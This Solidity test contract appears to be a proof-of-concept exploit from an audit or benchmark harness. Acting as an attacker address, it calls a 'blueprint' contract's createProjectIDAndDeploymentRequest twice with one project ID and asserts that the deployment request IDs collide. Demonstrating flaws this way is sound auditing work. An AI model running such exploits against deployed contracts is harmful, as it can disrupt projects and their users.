// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        bytes32 pid = keccak256("collision-project");

        vm.startPrank(attacker);

        (bool ok1, bytes memory ret1) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                pid,
                "proposalA",
                "urlA"
            )
        );
        assertTrue(ok1, "first deployment request failed");
        bytes32 req1 = abi.decode(ret1, (bytes32));

        (bool ok2, bytes memory ret2) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                pid,
                "proposalB",
                "urlB"
            )
        );

        vm.stopPrank();

        assertTrue(ok2, "second deployment request reverted; no collision possible");
        bytes32 req2 = abi.decode(ret2, (bytes32));
        assertEq(req1, req2, "deployment request IDs did not collide");
    }
}
